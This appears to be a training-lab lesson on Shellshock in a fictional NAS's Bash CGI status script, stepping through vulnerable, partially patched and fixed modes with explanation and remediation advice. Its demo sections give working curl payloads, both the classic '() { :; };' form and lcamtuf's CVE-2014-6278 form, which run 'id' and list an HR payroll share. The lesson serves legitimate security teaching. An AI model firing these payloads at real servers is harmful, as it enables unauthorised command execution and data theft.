---
id: shellshock-cgi
category: A06
vulnerability: Outdated appliance firmware
title: A NAS's status script runs on an old Bash, and any request header is a command
target: intranet
entry: status
modes: vulnerable, naive, fixed
order: 30
cwe: CWE-78
severity: 5
severity_reason: Anyone on the office network runs commands on the NAS
guide-1-why: Find the version first. `vulncheck.py` reads the status script's own answer, which names its shell, `GNU bash 4.3.0`, and matches it against an advisory snapshot. Six advisories, the first CVE-2014-6271, Shellshock.
guide-2-why: The NAS's admin console, as anyone on the office network can open it. Its Status panel is the same script, `cgi-bin/status.cgi`, drawn in the page.
guide-3-why: Apache hands every request header to a CGI as an environment variable. `curl -A` sets `User-Agent` to a function definition with a command after it, and Bash 4.3 runs that command as it starts. It prints a header first, so `id`'s output is the answer.
guide-4-why: The same header with another command: the HR share's backups, listed by the web server's own user.
guide-5-why: The vendor's September 2014 hotfix: Bash 4.3 with patches 001 to 026. The scan still lists four advisories, CVE-2014-6278 among them.
guide-6-why: The same classic payload on 4.3.26. Patch 025 stops what follows a definition, so only the normal status comes back.
guide-7-why: lcamtuf's CVE-2014-6278 form. The parser of 4.3.26 still reads every variable that starts with `() {` as a function, and this definition makes it run the block after it.
guide-8-why: The same form with the `ls`: the HR share, as on Vulnerable.
guide-9-why: The current firmware's script runs the operating system's Bash 5. The scan finds no known advisories.
guide-10-why: The classic payload: the normal status. Bash 5 imports functions only from variables named `BASH_FUNC_…`, so `User-Agent` is just text.
guide-11-why: The CVE-2014-6278 form: the normal status too. No request header is ever parsed as code.
guide-3-highlight: uid=33(www-data)
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html
source: intranet/src/variants/shellshock-cgi
summary-vulnerability: The NAS's status script runs on Bash 4.3.0, which runs commands it finds after a function definition in its environment: every request header.
summary-exploit: A `User-Agent` of `() { :; };` and a command runs it as `www-data`: `id`, then the listing of HR's payroll backups.
summary-fix: Fixed's shebang names the system's maintained Bash 5.2. Patching only to 4.3.26 still left CVE-2014-6278 open.
---

## What

Nordvik's file server is a **Fjordstore NAS-2400** in the server room: HR's backups, Finance's archive, IT's disk
images. Its admin console has a Status panel, and like many appliances built in 2014 that panel is a small **Bash
CGI script**, `cgi-bin/status.cgi`, that the web server runs on every request. Nobody at Nordvik wrote it, and nobody
has updated the NAS since it was installed.

The script itself is harmless: it prints a header, the shell's version, the uptime and the volumes, and reads no
input. The flaw is in the **shell the firmware ships**. An old Bash runs commands it finds in its environment, and a
CGI's environment holds every request header. That is **OS command injection** through a **vulnerable and outdated
component**. A component you never wrote is still your code: here it is the shell under your script, on a box nobody
patches.

Here the Victim pane is the attacker's own browser on the office network, and the terminal is the attacker's
laptop: a browser cannot choose its `User-Agent` header, `curl` can.

## Demo

**1. Vulnerable.** The attacker first finds the version. `vulncheck.py` reads the status script's answer and
matches what it finds against an advisory snapshot:

```attacker-terminal
/opt/tools/vulncheck.py http://10.68.0.13:8080/v/shellshock-cgi/vulnerable/cgi-bin/status.cgi
```

`bash 4.3.0  (page)`, and six advisories under it, the first `CVE-2014-6271  critical`: Shellshock. The script says
which shell it runs on, in its own status line. The console shows the same panel to anyone who opens it:

```victim-link
status
```

The Status panel: `Fjordstore NAS-2400 · status`, `Shell: GNU bash 4.3.0`, the uptime and two healthy volumes. No
sign-in: status pages on appliances seldom have one. Now the same script, with a function definition as the
`User-Agent` and a command after it:

```attacker-terminal
curl -s -A '() { :; }; echo Content-Type: text/plain; echo; /usr/bin/id' http://10.68.0.13:8080/v/shellshock-cgi/vulnerable/cgi-bin/status.cgi
```

`uid=33(www-data) gid=33(www-data) groups=33(www-data)`: the NAS's web server ran `id` and sent its output as the
answer. The payload prints a `Content-Type` line and a blank line first, so Apache takes them as the script's header
and everything after as the body. There is nothing in the presenter's trace: the status script posts no events, so
the terminal is the evidence. The commands use full paths because Bash runs them while it imports the variables,
before `PATH` is set. Now something worth taking, the HR share:

```attacker-terminal
curl -s -A '() { :; }; echo Content-Type: text/plain; echo; /usr/bin/ls -l /var/www/data/fjordstore/shares/hr' http://10.68.0.13:8080/v/shellshock-cgi/vulnerable/cgi-bin/status.cgi
```

`payroll-2021-11.zip`, `payroll-2021-12.zip`, `staff-contracts-2021.zip`. Any command the web server's user may run,
from anyone who can reach the NAS.

**2. Naive fix.** In September 2014 the vendor shipped a hotfix with the first two Shellshock patches, 025 and 026:
Bash 4.3.26. Switch to *Naive fix* (press `2`) and scan it:

```attacker-terminal
/opt/tools/vulncheck.py http://10.68.0.13:8080/v/shellshock-cgi/naive/cgi-bin/status.cgi
```

`bash 4.3.26`: CVE-2014-6271 and CVE-2014-7169 are gone, but CVE-2014-6277, CVE-2014-6278, CVE-2014-7186 and
CVE-2014-7187 are still listed. The classic payload:

```attacker-terminal
curl -s -A '() { :; }; echo Content-Type: text/plain; echo; /usr/bin/id' http://10.68.0.13:8080/v/shellshock-cgi/naive/cgi-bin/status.cgi
```

Only the normal status: `Fjordstore NAS-2400 · status`, `Shell: GNU bash 4.3.26`. The hotfix stops commands after a
definition. But this Bash still parses every variable that starts with `() {` as a function, and its parser had more
bugs. Michał Zalewski (lcamtuf) found one within days, CVE-2014-6278:

```attacker-terminal
curl -s -A '() { _; } >_[$($())] { echo Content-Type: text/plain; echo; id; }' http://10.68.0.13:8080/v/shellshock-cgi/naive/cgi-bin/status.cgi
```

`uid=33(www-data) …`, and the normal status after it: the definition itself makes the parser run the block, and then
the script runs as usual. The HR share:

```attacker-terminal
curl -s -A '() { _; } >_[$($())] { echo Content-Type: text/plain; echo; ls -l /var/www/data/fjordstore/shares/hr; }' http://10.68.0.13:8080/v/shellshock-cgi/naive/cgi-bin/status.cgi
```

The same three files. The hotfix closed the payload everyone had seen, not the way in.

**3. Fixed.** Switch to *Fixed* (press `3`). The current firmware's scripts run the operating system's maintained
Bash:

```attacker-terminal
/opt/tools/vulncheck.py http://10.68.0.13:8080/v/shellshock-cgi/fixed/cgi-bin/status.cgi
```

A `bash 5` version (the image's own Bash, which is updated with the image) and `no known advisories`. The classic payload:

```attacker-terminal
curl -s -A '() { :; }; echo Content-Type: text/plain; echo; /usr/bin/id' http://10.68.0.13:8080/v/shellshock-cgi/fixed/cgi-bin/status.cgi
```

and lcamtuf's form:

```attacker-terminal
curl -s -A '() { _; } >_[$($())] { echo Content-Type: text/plain; echo; id; }' http://10.68.0.13:8080/v/shellshock-cgi/fixed/cgi-bin/status.cgi
```

Both answer with the normal status and `Volume 1` in the list. The header is only text.

## Why

The three mode files are the same script. The status line it prints is how the scan found the version:

```bash
echo "Shell: GNU bash ${BASH_VERSION%%(*}"
```

What decides is its first line, the shell the firmware runs it with (`vulnerable.cgi`):

```bash
#!/opt/bash-4.3.0/bin/bash
```

- **mod_cgi puts the request in the environment.** The CGI standard (RFC 3875) passes every request header as a
  variable: `User-Agent` becomes `HTTP_USER_AGENT`, `Referer` becomes `HTTP_REFERER`, and so on. The script never
  reads them, but its shell sees them all as it starts.
- **Bash before the Shellshock patches imported functions from any variable.** To pass a function to a child
  process, Bash wrote it into a variable as its source, and a starting Bash read every variable whose value began
  with `() {` as a function definition. It handed the whole value to its parser, which did not stop at the end of
  the definition:

  ```text
  HTTP_USER_AGENT='() { :; }; echo Content-Type: text/plain; echo; /usr/bin/id'
  ```

  `() { :; }` defines a function that does nothing; `; echo …; /usr/bin/id` runs as Bash starts, before the
  script's first line (CVE-2014-6271).

The naive fix, `naive.cgi`, runs the hotfix's Bash:

```bash
#!/opt/bash-4.3.26/bin/bash
```

- **Patch 025 stopped the commands after a definition, patch 026 a parser state it left behind** (CVE-2014-7169).
  Both kept the design: any variable that looked like a function was still parsed as one.
- **The parser itself was the attack surface.** lcamtuf's `() { _; } >_[$($())] { …; }` is a single "definition"
  that a parser bug turns into running the block (CVE-2014-6278). Patch 027 closed it for good, not by fixing that
  one bug but by changing what is imported: only variables named `BASH_FUNC_<name>%%`, which no request header can
  be. Patch 028 fixed two more parser memory errors (CVE-2014-7186, CVE-2014-7187).
- **The script was never the problem**, and no change to it would have helped: the commands run before its first
  line. Only the shell's version mattered, and the NAS had no way to update it but the vendor's firmware.

## Fix

Fixed runs the system's maintained Bash, 5.2 in this image (`fixed.cgi`):

```bash
#!/bin/bash
```

- **Upgrade past every advisory, not the one in the news.** The hotfix was 4.3.26; the import design was changed in
  patch 027 (Bash 4.3.27) and the last parser fixes came in patch 028. A version check against an advisory database
  (vulncheck here, Trivy or grype on a real image) shows "still in range" after a partial upgrade.
- **Know what each device runs, and who updates it.** An appliance is a dependency too: list its firmware and the
  components in it (an SBOM, or the vendor's advisories), and replace devices whose vendor no longer ships updates.
- **Do not put a shell between the network and your code.** A status page needs no CGI in Bash: a CGI that must
  exist should be a small compiled or interpreted program that starts no shell, and the web server should pass it
  only the variables it needs.
- **Limit what the web server's user can read**, so a command it runs cannot list HR's backups: the share belongs to
  the file service, not to the console's user.

The diff below is the real change between the vulnerable and the fixed mode file: the shebang, and the marker line that goes with the old shell.

## Recap

- A component's bug is your bug, even when it is the shell under a three-line script on a box nobody patches.
- Bash before Shellshock's patches ran commands from any environment variable that looked like a function, and CGI
  puts every request header in the environment.
- The September 2014 hotfix (patches 025 and 026) stopped the classic payload; CVE-2014-6278 still ran until patch
  027 changed which variables are imported at all.
- Upgrade past every advisory, inventory the firmware you run, and keep shells out of request handling.
- Weakness: [CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')](https://cwe.mitre.org/data/definitions/78.html),
  in a component that is [CWE-1104: Use of Unmaintained Third Party Components](https://cwe.mitre.org/data/definitions/1104.html).
- Further reading: the [OWASP Vulnerable Dependency Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html)
  and the [OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html).
